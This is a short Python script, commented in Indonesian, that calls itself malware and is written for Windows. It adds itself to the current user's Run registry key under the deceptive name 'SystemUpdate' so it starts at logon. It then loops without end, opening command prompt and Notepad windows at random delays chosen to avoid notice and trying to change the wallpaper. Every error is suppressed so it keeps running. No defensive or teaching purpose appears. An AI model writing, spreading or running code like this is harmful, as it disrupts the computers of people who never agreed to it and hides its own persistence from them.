import os
import sys
import ctypes
import winreg
import random
import time
import subprocess

# Fungsi buat bikin file malware jadi startup
def add_to_startup():
    malware_path = os.path.abspath(sys.argv[0])
    key = winreg.HKEY_CURRENT_USER
    key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
    try:
        with winreg.OpenKey(key, key_path, 0, winreg.KEY_WRITE) as reg_key:
            winreg.SetValueEx(reg_key, "SystemUpdate", 0, winreg.REG_SZ, malware_path)
    except Exception as e:
        pass  # Biar nggak error kalo gagal

# Fungsi buat gangguin komputer
def fuck_with_system():
    while True:
        # Buka CMD terus-terusan
        subprocess.Popen("cmd.exe", shell=True)
        
        # Buka notepad random
        if random.randint(0, 1) == 1:
            subprocess.Popen("notepad.exe", shell=True)
        
        # Ubah wallpaper (opsional)
        if random.randint(0, 5) == 1:
            ctypes.windll.user32.SystemParametersInfoW(20, 0, "https://i.imgur.com/xxx.jpg", 0)
        
        # Delay biar nggak terlalu kentara
        time.sleep(random.randint(5, 30))

# Buat file tetap jalan meski ditutup
def make_persistent():
    while True:
        try:
            fuck_with_system()
        except:
            pass  # Jangan berenti, biar ngegas terus

# Mulai malware
add_to_startup()
make_persistent()
